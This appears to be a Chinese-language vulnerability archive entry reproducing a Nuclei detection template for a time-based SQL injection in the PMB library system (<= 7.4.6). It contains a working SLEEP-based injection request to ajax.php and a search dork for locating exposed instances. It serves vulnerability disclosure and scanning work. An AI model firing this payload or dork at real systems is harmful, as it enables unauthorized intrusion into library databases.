---
title: 'pmb-sqli: PMB <= 7.4.6 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: sigb
product: PMB
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pmb-sqli.yaml
biupoc_url: https://poc.biu.life/ti/OFHs7CQSqH5Q-3kZiZ2ccS11IK8IMamJxu_9qp6OUkomZNp-bkOXf5iaXkNrZR-om9jR2yG0_GgGOIopzJY
references:
- https://www.exploit-db.com/exploits/51197
- https://www.vulncheck.com/advisories/pmb-sql-injection-vulnerability-via-unsanitized-storage-parameter
- https://github.com/advisories/GHSA-pxx7-72gh-6rgr
- https://nvd.nist.gov/vuln/detail/CVE-2023-53982
- https://cve.imfht.com/detail/CVE-2023-53982?lang=en
- https://mondoo.com/vulnerability-intelligence/vulnerability/CVE-2023-53982
- https://www.nmmapper.com/nvd/cve/CVE-2023-53982/
- https://github.com/advisories/GHSA-2r99-5vhm-3fpm
---

# pmb-sqli: PMB <= 7.4.6 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OFHs7CQSqH5Q-3kZiZ2ccS11IK8IMamJxu_9qp6OUkomZNp-bkOXf5iaXkNrZR-om9jR2yG0_GgGOIopzJY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PMB
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PMB is a completely free ILS (Integrated Library management System). The domain of software for libraries is almost exclusively occupied by proprietary products. We are some librarians, users and developers deploring this state of affairs.

## PoC

```yaml
id: pmb-sqli

info:
  name: PMB <= 7.4.6 - SQL Injection
  author: r3Y3r53
  severity: high
  description: |
    PMB is a completely free ILS (Integrated Library management System). The domain of software for libraries is almost exclusively occupied by proprietary products. We are some librarians, users and developers deploring this state of affairs.
  reference:
    - https://www.exploit-db.com/exploits/51197
    - https://vulners.com/exploitdb/EDB-ID:51197
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    google-query: inurl:"opac_css"
  tags: time-based-sqli,sqli,unauth,pmb,vuln

http:
  - raw:
      - |
        @timeout: 15s
        GET /pmb/opac_css/ajax.php?categ=storage&datetime=undefined&id=1%20AND%20(SELECT%20*%20FROM%20(SELECT(SLEEP(7)))SHde)&module=ajax&sub=save&token=undefined HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(content_type, "text/html")'
          - 'contains(header, "PmbOpac")'
          - 'duration>=7'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100b6444fad96856c11a5d34843346caa910e151bc51421bba1b91d755c48992865022100dc90a05f15da0fe3b07c2555995478c0c2ec2d95899b0027f15afedf579746e3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pmb-sqli-pmb-7-4-6-sql-injection.yaml`](../../pocs/2025/2025_pmb-sqli-pmb-7-4-6-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pmb-sqli.yaml
- https://www.exploit-db.com/exploits/51197
- https://www.vulncheck.com/advisories/pmb-sql-injection-vulnerability-via-unsanitized-storage-parameter
- https://github.com/advisories/GHSA-pxx7-72gh-6rgr
- https://nvd.nist.gov/vuln/detail/CVE-2023-53982
- https://cve.imfht.com/detail/CVE-2023-53982?lang=en
- https://mondoo.com/vulnerability-intelligence/vulnerability/CVE-2023-53982
- https://www.nmmapper.com/nvd/cve/CVE-2023-53982/
- https://github.com/advisories/GHSA-2r99-5vhm-3fpm
